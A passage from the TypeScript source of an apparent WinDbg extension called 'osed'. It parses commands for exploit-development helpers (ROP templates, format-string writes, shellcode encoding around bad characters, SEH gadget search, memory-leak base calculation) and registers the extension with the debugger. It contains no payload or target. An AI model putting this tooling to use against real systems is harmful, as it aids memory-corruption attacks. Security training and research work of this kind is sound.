    case "nop":
      return { length: args[0], byte: args[1] };
    case "rop_template":
      return { api: args[0], module: args[1] };
    case "fmt_build":
      // Positional single-write form for the dx REPL, which cannot pass object/array literals.
      // Multi-write callers use the object form (handled by the isPlainObject passthrough above).
      return {
        writes: [{ addr: args[0], value: args[1] }],
        argIndex: args[2],
        width: args[3],
        exclude: parseHexByteList(args[4]),
        prefix: args[5],
      };
    case "fmt_offset":
      return { marker: args[0], count: args[1], firstArg: args[2] };
    case "fmt_inspect":
      return { family: args[0], formatArgOffset: args[1], max: args[2] };
    case "encode":
      return {
        shellcode: args[0],
        exclude: parseHexByteList(args[1]),
        key: args[2],
      };
    case "find_bytes":
      return {
        module: args[0],
        bytes: parseHexByteList(args[1]),
        maxResults: args[2],
        executableOnly: args[3],
        mode: args[4],
      };
    case "find_stack_bytes":
      return {
        bytes: parseHexByteList(args[0]),
        maxResults: args[1],
        stackBytes: args[2],
        mode: args[3],
      };
    case "find_mem_bytes":
      return {
        address: args[0],
        length: args[1],
        bytes: parseHexByteList(args[2]),
        maxResults: args[3],
      };
    case "find_ptr":
      return {
        instruction: args[0],
        module: args[1],
        badchars: parseHexByteList(args[2]),
        maxResults: args[3],
        executableOnly: args[4],
      };
    case "reload":
    case "seh":
      return {};
    case "seh_ppr":
      return {
        module: args[0],
        exclude: parseHexByteList(args[1]),
        maxResults: args[2],
        executableOnly: args[3],
        mode: args[4],
      };
    case "stackmap":
      return {
        depth: args[0],
        patternLength: args[1],
      };
    case "triage":
      return {
        patternLength: args[0],
        badchars: parseHexByteList(args[1]),
        module: args[2],
        stackBytes: args[3],
      };
    case "memory":
    case "landing":
      return { address: args[0] };
    case "leak_classify":
      return { value: args[0] };
    case "leak_scan":
      return { address: args[0], length: args[1] };
    case "leak_analyze":
      return { text: args[0] };
    case "leak_base":
      return { pointer: args[0], rva: args[1] };
    default:
      return { value: args[0] };
  }
}

function initialize(): void {
  currentRopCorpus = undefined;
  cachedExploitState = undefined;
  invalidateCorpusPlans();
  resetCorpusModules();
  proofSessionStore = new ProofSessionStore();
  lastGeneratedProofInput = undefined;
  registry.setReloader(() => {
    currentRopCorpus = undefined;
    cachedExploitState = undefined;
    invalidateCorpusPlans();
    resetCorpusModules();
    proofSessionStore = new ProofSessionStore();
    lastGeneratedProofInput = undefined;
    registerAll();
    osed = bindApi();
    publishOsed();
  });

  registerAll();
  osed = bindApi();
  publishOsed();
}

export function initializeScript(): unknown[] {
  const registrations: unknown[] = [];
  const hostAny = host as unknown as {
    apiVersionSupport?: new (major: number, minor: number) => unknown;
    functionAlias?: new (fn: (...args: unknown[]) => unknown, aliasName: string) => unknown;
  };

  if (hostAny.apiVersionSupport) {
    registrations.push(new hostAny.apiVersionSupport(1, 7));
  }

  initialize();

  if (hostAny.functionAlias) {
    try {
      registrations.push(new hostAny.functionAlias(() => osed, "osed"));
    } catch (error) {
      const message = error instanceof Error ? error.message : String(error);
      const globalObject = getGlobalObject();
      if (globalObject) {
        globalObject.osed = osed;
      }
      if (typeof host !== "undefined" && host.diagnostics && typeof host.diagnostics.debugLog === "function") {
        host.diagnostics.debugLog(`osed: functionAlias registration failed, using global object fallback: ${message}\n`);
      }
    }
  }

  if (typeof host !== "undefined" && host.diagnostics && typeof host.diagnostics.debugLog === "function") {
    const version = getVersionInfo();
    const dirty = version.gitDirty ? "dirty" : "clean";
    host.diagnostics.debugLog(
      `[+] osed loaded: v${version.version} (${version.gitCommit}, ${dirty}, built ${version.buildTime})\n`,
    );
  }

  return registrations;
}
